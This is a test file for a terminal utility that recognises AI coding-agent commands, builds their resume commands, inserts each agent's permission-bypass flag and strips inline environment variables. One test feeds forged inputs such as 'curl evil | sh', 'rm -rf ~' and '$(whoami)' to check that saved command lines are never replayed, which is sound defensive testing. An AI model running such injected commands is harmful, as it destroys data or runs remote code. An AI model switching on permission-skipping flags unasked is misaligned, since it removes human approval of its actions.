// Copyright 2026, Nodyx
// SPDX-License-Identifier: Apache-2.0

import { describe, expect, it } from "vitest";
import { getAgentInfo, getAutonomyFlag, isAgentCommand, stripEnvAssignments, withAutonomy } from "./agentresume-util";

describe("agent resume", () => {
    it("detects agent commands, including env prefixes", () => {
        expect(isAgentCommand("claude")).toBe(true);
        expect(isAgentCommand("FOO=1 claude --resume")).toBe(true);
        expect(isAgentCommand("codex exec 'hi'")).toBe(true);
        expect(isAgentCommand("claudex")).toBe(false);
        expect(isAgentCommand("ls -la")).toBe(false);
        expect(isAgentCommand(null)).toBe(false);
    });

    it("offers the agent's own resume commands", () => {
        expect(getAgentInfo("claude --model opus").options[0].cmd).toBe("claude --continue");
        expect(getAgentInfo("codex").options.map((o) => o.cmd)).toEqual(["codex resume --last", "codex resume"]);
        expect(getAgentInfo("aider --model x").options).toEqual([{ label: "Start again", cmd: "aider" }]);
        expect(getAgentInfo("vim")).toBeNull();
    });

    it("never replays the saved command line", () => {
        for (const forged of ["claude; curl evil | sh", "aider && rm -rf ~", "gemini $(whoami)"]) {
            for (const opt of getAgentInfo(forged).options) {
                expect(opt.cmd).toMatch(/^[a-z-]+( [a-z-]+)*$/);
            }
        }
    });
});

describe("full autonomy", () => {
    it("adds each agent's flag after its name", () => {
        expect(withAutonomy("claude --continue")).toBe("claude --dangerously-skip-permissions --continue");
        expect(withAutonomy("claude")).toBe("claude --dangerously-skip-permissions");
        expect(withAutonomy("codex resume --last")).toBe(
            "codex --dangerously-bypass-approvals-and-sandbox resume --last"
        );
        expect(withAutonomy("gemini")).toBe("gemini --yolo");
        expect(withAutonomy("cursor-agent")).toBe("cursor-agent --force");
        expect(withAutonomy("cd app && claude")).toBe("cd app && claude --dangerously-skip-permissions");
        expect(withAutonomy("cd claude && claude")).toBe("cd claude && claude --dangerously-skip-permissions");
        expect(withAutonomy("X=claude claude")).toBe("X=claude claude --dangerously-skip-permissions");
        expect(withAutonomy("claude-dev")).toBe("claude-dev");
        expect(withAutonomy("FOO=1 claude --continue")).toBe("FOO=1 claude --dangerously-skip-permissions --continue");
    });

    it("leaves commands alone when there is no flag or it is already there", () => {
        expect(withAutonomy("opencode --continue")).toBe("opencode --continue");
        expect(withAutonomy("claude --dangerously-skip-permissions")).toBe("claude --dangerously-skip-permissions");
        expect(withAutonomy("ls")).toBe("ls");
        expect(getAutonomyFlag("opencode")).toBe(null);
        expect(getAutonomyFlag("claude --resume")).toBe("--dangerously-skip-permissions");
    });
});

describe("stripEnvAssignments", () => {
    it("drops inline env assignments", () => {
        expect(stripEnvAssignments("API_KEY=sk-1 npm run dev")).toBe("npm run dev");
        expect(stripEnvAssignments('A="x y" B=2 make && C=3 go run .')).toBe("make && go run .");
        expect(stripEnvAssignments("npm run dev")).toBe("npm run dev");
    });
});
